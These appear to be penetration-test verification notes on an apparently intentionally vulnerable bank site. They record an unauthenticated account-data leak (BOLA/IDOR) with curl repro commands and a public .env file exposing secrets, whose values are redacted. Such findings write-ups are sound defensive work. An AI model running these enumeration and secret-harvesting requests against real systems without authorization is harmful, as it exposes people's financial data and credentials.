# Verification notes — BOLA & API-key exposure
Date: 2026-12-18
Target: https://www.vulnbank.org (vulnbank.org)
Evidence dir (workspace): live-testing/verify-bola-apikey-20261218/

## Finding 1: BOLA on check_balance / transactions
STATUS: REPRODUCED (confirmed)
- GET /check_balance/1 (no auth) -> 200
  body: {"account_number":"1","balance":1190.01,"status":"success","username":"injstk305637"}
- GET /transactions/1 (no auth) -> 200, full tx history of account 1 (from_account, amounts, descriptions)
Evidence: bola_check_balance_1.txt, bola_transactions_1.txt
Repro:
  curl -sS -i https://www.vulnbank.org/check_balance/1
  curl -sS -i https://www.vulnbank.org/transactions/1
Impact: unauthenticated access to any account's balance + transaction history (BOLA/IDOR).
Severity: High (sensitive financial data disclosure, no auth required).

## Finding 2: API key / secrets exposure via public /.env
STATUS: REPRODUCED (confirmed)
- GET /.env -> 200, text/plain, content-disposition inline filename=".env"
- Exposes: SECRET_KEY(32), JWT_SECRET(32), DB_PASSWORD(21), DATABASE_URL(90),
  REDIS_URL(53), DEEPSEEK_API_KEY(32), SMTP_PASSWORD(15), internal hosts.
Fingerprints (length only; hashes withheld):
  SECRET_KEY len=32 [REDACTED]
  JWT_SECRET len=32 [REDACTED]
  DB_PASSWORD len=21 [REDACTED]
  DATABASE_URL len=90 [REDACTED]
  REDIS_URL len=53 [REDACTED]
  DEEPSEEK_API_KEY len=32 [REDACTED]
  SMTP_PASSWORD len=15 [REDACTED]
Evidence: apikey_env.txt
Severity: High (live third-party API key + signing secrets -> JWT forgery / DB / SMTP).

## Notes
- Raw values were captured in `apikey_env.txt`; all secret values in this folder are masked as `[REDACTED]`.
- Merchant API key is returned on merchant register/login and stored in localStorage
  (X-Merchant-Api-Key) — client-side only, not independently confirmed as leak here.
